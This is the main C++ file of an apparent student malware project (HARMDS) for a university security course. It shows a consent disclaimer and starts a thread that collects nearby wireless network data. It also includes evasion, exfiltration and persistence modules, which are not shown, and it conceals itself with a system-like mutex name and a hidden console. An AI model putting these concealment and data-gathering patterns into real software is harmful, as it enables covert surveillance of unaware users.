#include <Windows.h>
#include <thread>
#include <iostream>
#include "./defenseEvasion/evasion.h"
#include "./exfiltration/exfil.h"
#include "./persistence/persist.h"
#include "./etw/session.h"

BOOL disclaimer() {
	int alert = MessageBox(NULL, L"This project was developed for the CYBER 344 BYU course and it is for educational use only. This project is not intended to be used for malicious purposes and the creators assumer no responsibilities for any damages or incidents that occur. By clicking 'yes' you agree with this statement and allow the program to run on this device. If 'no' is selected the program will terminate.", L"DISCLAIMER", MB_YESNO | MB_ICONWARNING | MB_TOPMOST);
	if (alert == IDNO) {
		MessageBox(NULL, L"Understood. The request will be honored.", L"HARMDS TERMINATE", MB_OK);
		return FALSE;
	}
	return TRUE;
}

int main() {
	// Sets a mutex so only one instance of HARMDS can run on a system
	HANDLE hMutex = CreateMutexW(NULL, FALSE, L"Global\\LANMAN_ETW_Tracer");
	DWORD mutexError = GetLastError();

	if (hMutex == NULL) {
		return 1;
	}
	if (GetLastError() == ERROR_ALREADY_EXISTS) {
		CloseHandle(hMutex);
		return 0;
	}

	// Backgrounds the terminal screen so it is less visible to a user
	FreeConsole(); 

	// Shows disclaimer and user chooses to agree or not
	BOOL result = 0;
	std::thread disclaim([&result]{ result = disclaimer(); });
	disclaim.join();
	if (result == FALSE) {
		goto noAgree;
	}

	// Startup sequence

	// text. ToDo: Figure out the order of events

	// ETW time - grabs information about connected wireless networks
	std::thread etwThread;
	etwThread = std::thread(StartEtwSession);

	// Shutdown sequence for agreeing with the disclaimer
	if (etwThread.joinable()) { etwThread.join(); } // Add one of these for each thread you make if you do not call join before the shutdown sequence.
	CloseHandle(hMutex);
	return 0;

	// Shutdown sequence for NOT agreeing with the disclaimer
noAgree:
	return 0;
}